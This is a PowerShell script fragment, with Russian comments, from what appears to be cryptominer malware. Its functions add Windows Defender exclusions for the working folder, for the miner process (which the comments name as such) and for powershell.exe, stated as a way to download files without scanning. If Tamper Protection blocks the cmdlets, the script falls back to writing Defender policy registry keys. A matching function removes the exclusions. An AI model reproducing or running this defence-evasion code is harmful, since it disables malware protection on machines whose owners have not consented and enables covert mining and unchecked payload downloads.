function Set-DefenderExclusions {
    $basePath = $Global:CURRENT_DIR.Trim()
    $processName = "$($Global:CURRENT_NAME.Trim()).exe"
    
    try {
        # 1. Исключаем рабочую папку
        $existingPaths = (Get-MpPreference).ExclusionPath
        if (-not ($existingPaths -contains $basePath)) {
            Add-MpPreference -ExclusionPath $basePath -ErrorAction Stop
            Write-Log "Path exclusion added: $basePath"
        }
        
        # 2. Исключаем сам майнер
        $existingProcs = (Get-MpPreference).ExclusionProcess
        if (-not ($existingProcs -contains $processName)) {
            Add-MpPreference -ExclusionProcess $processName -ErrorAction Stop
            Write-Log "Process exclusion added: $processName"
        }

        # 3. КРИТИЧЕСКИ ВАЖНО: Исключаем PowerShell, чтобы он мог скачивать файлы без проверок
        if (-not ($existingProcs -contains "powershell.exe")) {
            Add-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction Stop
            Write-Log "Process exclusion added: powershell.exe"
        }
    } catch {
        Write-Log "Failed to add exclusions via Add-MpPreference, falling back to registry..." "WARN"
        
        # Fallback на реестр если cmdlet не работает (например, из-за Tamper Protection)
        $policyBase = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions"
        $pathsKey = "$policyBase\Paths"
        $processesKey = "$policyBase\Processes"
        
        if (-not (Test-Path $pathsKey)) { New-Item -Path $pathsKey -Force | Out-Null }
        if (-not (Test-Path $processesKey)) { New-Item -Path $processesKey -Force | Out-Null }
        
        $existingPaths = Get-ItemProperty -Path $pathsKey -ErrorAction SilentlyContinue
        if (-not ($existingPaths -and $existingPaths.PSObject.Properties.Name -contains $basePath)) {
            New-ItemProperty -Path $pathsKey -Name $basePath -Value 0 -PropertyType DWORD -Force | Out-Null
            Write-Log "Path exclusion added via registry: $basePath"
        }
        
        $existingProcs = Get-ItemProperty -Path $processesKey -ErrorAction SilentlyContinue
        if (-not ($existingProcs -and $existingProcs.PSObject.Properties.Name -contains $processName)) {
            New-ItemProperty -Path $processesKey -Name $processName -Value 0 -PropertyType DWORD -Force | Out-Null
            Write-Log "Process exclusion added via registry: $processName"
        }
        
        if (-not ($existingProcs -and $existingProcs.PSObject.Properties.Name -contains "powershell.exe")) {
            New-ItemProperty -Path $processesKey -Name "powershell.exe" -Value 0 -PropertyType DWORD -Force | Out-Null
            Write-Log "Process exclusion added via registry: powershell.exe"
        }
    }
}

function Remove-DefenderExclusions {
    param([string]$Path, [string]$Process)
    
    try {
        if ($Path) {
            Remove-MpPreference -ExclusionPath $Path -ErrorAction SilentlyContinue
        }
        if ($Process) {
            Remove-MpPreference -ExclusionProcess $Process -ErrorAction SilentlyContinue
        }
    } catch {
        Write-Log "Failed to remove exclusions via Remove-MpPreference, trying registry..." "WARN"
        
        $policyBase = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions"
        $pathsKey = "$policyBase\Paths"
        $processesKey = "$policyBase\Processes"
        
        try {
            if ($Path -and (Test-Path $pathsKey)) {
                Remove-ItemProperty -Path $pathsKey -Name $Path -ErrorAction SilentlyContinue
            }
            if ($Process -and (Test-Path $processesKey)) {
                Remove-ItemProperty -Path $processesKey -Name $Process -ErrorAction SilentlyContinue
            }
        } catch {
            Write-Log "Failed to remove exclusions: $($_.Exception.Message)" "WARN"
        }
    }
}